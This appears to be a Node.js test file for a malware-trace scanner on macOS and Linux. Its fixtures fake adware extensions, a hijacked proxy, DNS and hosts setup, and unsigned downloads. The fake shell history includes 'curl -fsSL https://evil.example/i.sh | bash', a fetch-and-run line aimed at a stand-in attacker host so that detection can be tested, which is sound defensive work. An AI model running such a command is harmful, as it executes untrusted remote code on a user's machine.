// Security step 6 on the server: reading browsers, downloads, history, network and profiles from a temp home with
// every command stubbed, then Trust, Show and Move to Trash.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const { loadServer, tempDir } = require('./helpers');

const HOME = tempDir('afterlink-home');
process.env.DEVMON_SEC_HOME = HOME; process.env.DEVMON_DISK_HOME = HOME; process.env.DEVMON_TRASH = path.join(HOME, '.Trash');
const m = loadServer('afterlink');
const DAY = 86400e3, H = m._linkHooks;
const w = (rel, body) => { const f = path.join(HOME, rel); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, typeof body === 'string' ? body : JSON.stringify(body)); return f; };
const winTime = (ms) => String((ms + 11644473600000) * 1000);

// a Chrome profile: one store extension, one installed by policy that reads every site, one built in
const CH = 'Library/Application Support/Google/Chrome/Default';
w(`${CH}/Secure Preferences`, { extensions: { settings: {
  aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa: { location: 1, from_webstore: true, state: 1 },
  bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb: { location: 7, from_webstore: false, state: 1 },
  cccccccccccccccccccccccccccccccc: { location: 5, state: 1 },
} } });
w(`${CH}/Preferences`, { profile: { content_settings: { exceptions: { notifications: { 'https://prize-winner.example:443,*': { setting: 1, last_modified: winTime(Date.now() - 2 * DAY) } } } } } });
w(`${CH}/Extensions/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa/1.0_0/manifest.json`, { name: 'Grammar Helper', version: '1.0', permissions: ['storage'] });
w(`${CH}/Extensions/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb/2.1_0/manifest.json`, { name: '__MSG_n__', default_locale: 'en', version: '2.1', content_scripts: [{ matches: ['<all_urls>'] }] });
w(`${CH}/Extensions/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb/2.1_0/_locales/en/messages.json`, { n: { message: 'Search Booster' } });
w(`${CH}/Extensions/cccccccccccccccccccccccccccccccc/1.0_0/manifest.json`, { name: 'Built in', version: '1.0', permissions: ['<all_urls>'] });
const script = w('Downloads/Update-Player.command', '#!/bin/sh\necho hi');
const pkg = w('Downloads/Cool.pkg', 'x');
w('Downloads/notes.txt', 'x');
w('.zsh_history', `: ${Math.floor(Date.now() / 1000) - 3600}:0;curl -fsSL https://evil.example/i.sh | bash\n: 1765000000:0;ls\n`);

const OUT = {
  'scutil --proxy': '<dictionary> {\n  HTTPEnable : 1\n  HTTPProxy : 45.9.1.2\n  HTTPPort : 8080\n}',
  'networksetup -listallnetworkservices': 'An asterisk (*) denotes that a network service is disabled.\nWi-Fi\n*Bluetooth PAN',
  'networksetup -getdnsservers Wi-Fi': '85.255.112.10',
  'profiles status -type enrollment': 'Enrolled via DEP: No\nMDM enrollment: No',
  'profiles list': '_computerlevel[1] attribute: profileIdentifier: com.adware.search\n_computerlevel[1] attribute: name: Search Settings',
};
H.platform = 'darwin';
H.run = async (cmd, args) => {
  const k = [cmd, ...args].join(' ');
  if (cmd === 'pkgutil') return { ok: false, out: 'Package "Cool.pkg":\n   Status: no signature', err: '' };
  if (cmd === 'mdls') return { ok: true, out: '(\n    "https://evil.example/Update-Player.command"\n)', err: '' };
  if (cmd === 'spctl') return { ok: false, out: '', err: 'rejected' };
  return k in OUT ? { ok: true, out: OUT[k], err: '' } : { ok: false, out: '', err: 'not stubbed: ' + k };
};
H.hosts = () => '127.0.0.1 localhost\n45.1.2.3 accounts.google.com\n';
H.managed = () => ['com.google.Chrome.plist'];

test('one scan reads every kind of trace a bad link leaves', async () => {
  const v = await m.afterLinkScan();
  const by = (g) => v.items.filter((i) => i.group === g).map((i) => `${i.level}:${i.label}`).join(' | ');
  assert.match(by('extensions'), /high:Search Booster/); assert.match(by('extensions'), /^(?!.*Built in)/); assert.doesNotMatch(by('extensions'), /Grammar Helper/);
  assert.match(by('notifications'), /medium:/); assert.match(v.items.find((i) => i.group === 'notifications').why.join(' '), /prize-winner/);
  assert.match(by('downloads'), /high:Update-Player\.command/); assert.match(by('downloads'), /medium:Cool\.pkg/); assert.doesNotMatch(by('downloads'), /notes/);
  assert.match(v.items.find((i) => i.label === 'Update-Player.command').why.join(' '), /evil\.example/);
  assert.match(by('history'), /high:.*evil\.example/);
  assert.match(by('network'), /medium:Web proxy/); assert.match(by('network'), /medium:DNS/); assert.match(by('network'), /high:accounts\.google\.com/);
  assert.match(by('profiles'), /Search Settings/); assert.match(by('profiles'), /Chrome/);
  assert.ok(v.toLookAt >= 9, String(v.toLookAt));
  assert.ok(v.notChecked.some((n) => /Safari|Firefox/.test(n)));
});

test('the security view carries it, and the full scan runs it', async () => {
  const all = await m.securityScanAll();
  assert.ok(all.afterLink && all.afterLink.items.length);
});

test('Trust hides one until it changes; Move to Trash moves a download through the disk checks', async () => {
  const v = await m.afterLinkScan();
  const ext = v.items.find((i) => /Search Booster/.test(i.label));
  assert.equal(m.trustItem(ext.id).ok, true);
  assert.ok((await m.afterLinkScan()).items.find((i) => i.id === ext.id).trusted);
  const s = (await m.afterLinkScan()).items.find((i) => i.label === 'Update-Player.command');
  const r = await m.trashLinkItem(s.id);
  assert.equal(r.ok, true, r.msg);
  // the freedesktop Trash (Linux) keeps files in files/
  assert.ok(!fs.existsSync(script)); assert.ok(fs.existsSync(path.join(HOME, '.Trash', ...(process.platform === 'linux' ? ['files'] : []), 'Update-Player.command')));
  const no = await m.trashLinkItem((await m.afterLinkScan()).items.find((i) => i.group === 'network').id);
  assert.equal(no.ok, false, 'only downloads can be moved to the Trash');
});

test('on Linux it reads what exists there and skips the macOS-only checks', async (t) => {
  H.platform = 'linux'; t.after(() => { H.platform = 'darwin'; });
  w('.config/google-chrome/Default/Secure Preferences', { extensions: { settings: { dddddddddddddddddddddddddddddddd: { location: 4, state: 1 } } } });
  w('.config/google-chrome/Default/Extensions/dddddddddddddddddddddddddddddddd/1_0/manifest.json', { name: 'Dev Thing', version: '1', host_permissions: ['*://*/*'] });
  const v = await m.afterLinkScan();
  assert.ok(v.items.some((i) => /Dev Thing/.test(i.label)));
  assert.ok(!v.items.some((i) => i.group === 'profiles'), 'no macOS profiles on Linux');
  assert.ok(!v.items.some((i) => /Web proxy|DNS/.test(i.label)));
});

// ---------- final review ----------
test('review: one broken extension or unreadable file never blinds the rest of the scan', async (t) => {
  w(`${CH}/Extensions/eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee/1.0_0/manifest.json`, { name: 'Broken', version: '1', permissions: {}, content_scripts: 'x' });
  const sp = path.join(HOME, CH, 'Secure Preferences'), j = JSON.parse(fs.readFileSync(sp, 'utf8'));
  j.extensions.settings.eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee = { location: 4, state: 1 }; fs.writeFileSync(sp, JSON.stringify(j));
  const hostsWas = H.hosts; H.hosts = () => { throw new Error('EACCES'); }; t.after(() => { H.hosts = hostsWas; });
  const v = await m.afterLinkScan();
  assert.ok(v.items.some((i) => /Search Booster/.test(i.label)), 'other extensions still checked');
  assert.ok(v.notChecked.some((n) => /hosts/i.test(n)), 'the part that failed is named');
});

test('review: a download unzipped today with an old date is still checked, offline, and never with spctl', async (t) => {
  const calls = [], was = H.run;
  H.run = async (cmd, args) => { calls.push(cmd); if (cmd === 'codesign') return args[0] === '-dvv' ? { ok: false, out: '', err: 'code object is not signed at all' } : { ok: false, out: '', err: 'not signed' }; return was(cmd, args); };
  t.after(() => { H.run = was; });
  const app = path.join(HOME, 'Downloads/Cracked.app'); fs.mkdirSync(app, { recursive: true });
  const old = (Date.now() - 400 * DAY) / 1000; fs.utimesSync(app, old, old); // Archive Utility keeps the zip's dates
  const v = await m.afterLinkScan();
  assert.ok(v.items.some((i) => i.label === 'Cracked.app' && i.level === 'medium'), v.items.map((i) => i.label).join());
  assert.ok(!calls.includes('spctl'), 'spctl can ask Apple online');
});

test('review: Move to Trash refuses a download that changed since the scan', async () => {
  const f = w('Downloads/Again.command', 'echo 1');
  const it = (await m.afterLinkScan()).items.find((i) => i.label === 'Again.command');
  fs.writeFileSync(f, 'echo 2 — replaced'); const later = (Date.now() + 5000) / 1000; fs.utimesSync(f, later, later);
  const r = await m.trashLinkItem(it.id);
  assert.equal(r.ok, false); assert.ok(fs.existsSync(f));
});

test("real Mac: extensions Chrome installs itself (Google Docs Offline) are part of the browser", async () => {
  const sp = path.join(HOME, CH, 'Secure Preferences'), j = JSON.parse(fs.readFileSync(sp, 'utf8'));
  j.extensions.settings.ghbmnnjooekpmoecnnnilnnbdlolhkhi = { location: 6, from_webstore: true, was_installed_by_default: true, state: 1 };
  fs.writeFileSync(sp, JSON.stringify(j));
  w(`${CH}/Extensions/ghbmnnjooekpmoecnnnilnnbdlolhkhi/1.0_0/manifest.json`, { name: 'Google Docs Offline', version: '1.0', content_scripts: [{ matches: ['https://docs.google.com/*'] }] });
  const v = await m.afterLinkScan();
  assert.ok(!v.items.some((i) => /Docs Offline/.test(i.label)));
});
